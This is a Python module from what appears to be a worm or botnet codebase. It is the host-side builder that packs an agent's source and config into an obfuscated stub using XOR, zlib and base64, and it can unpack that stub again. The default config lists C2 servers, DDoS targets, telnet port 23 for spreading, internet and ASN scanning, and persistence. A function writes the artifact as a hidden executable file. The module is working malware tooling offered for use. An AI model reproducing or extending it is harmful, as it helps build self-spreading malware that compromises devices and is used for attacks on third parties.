"""Build and inspect worm artifacts.

The packer itself lives in agent.py, next to the code it has to reproduce on
a victim. This module is the host-side view: source, default config, unpack
for tests.
"""
import base64
import hashlib
import json
import os
import pathlib
import re
import zlib

from . import agent

SOURCE = pathlib.Path(agent.__file__).read_bytes()

PARTS = re.compile(
    rb'_K = bytes\.fromhex\("([0-9a-f]+)"\)\n'
    rb'_N = bytes\.fromhex\("([0-9a-f]+)"\)\n'
    rb'_B = base64\.b64decode\("""([^"]+)"""\)\n'
    rb'_S = "([0-9a-f]{64})"')


def build(cfg, source=None, seed=None):
    return agent.pack(source or SOURCE, cfg, seed=seed)


def unpack(artifact):
    """Return (config, source) from a stub, verifying its checksum."""
    match = PARTS.search(artifact)
    if not match:
        raise ValueError("not a worm stub")
    key, nonce, body, digest = match.groups()
    try:
        raw = zlib.decompress(agent.xor(base64.b64decode(body),
                                        bytes.fromhex(key.decode()),
                                        bytes.fromhex(nonce.decode())))
    except (ValueError, zlib.error) as exc:
        raise ValueError("damaged body") from exc
    if hashlib.sha256(raw).hexdigest() != digest.decode():
        raise ValueError("checksum mismatch")
    head, _, source = raw.partition(agent.SPLIT)
    return json.loads(head[len(agent.MAGIC):]), source


def default_cfg(secret=None, c2=None, **over):
    cfg = {
        "id": "test" + agent.rnd(6),
        "secret": secret or agent.rnd(32),
        "c2": c2 or [],
        "dd": [],
        "dns": "",
        "ports": "23",
        "interval": 30,
        "spread_interval": 900,
        "internet": 0,
        "asns": [],
        "persist": False,
    }
    cfg.update(over)
    return cfg


def write(artifact, directory=None):
    directory = directory or agent.runtime_dir()
    path = os.path.join(directory, ".w" + agent.rnd(8))
    with open(path, "wb") as handle:
        handle.write(artifact)
    os.chmod(path, 0o700)
    return path


def main(argv=None):
    data = build(default_cfg())
    path = write(data)
    print(path, len(data), hashlib.sha256(data).hexdigest()[:16])
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
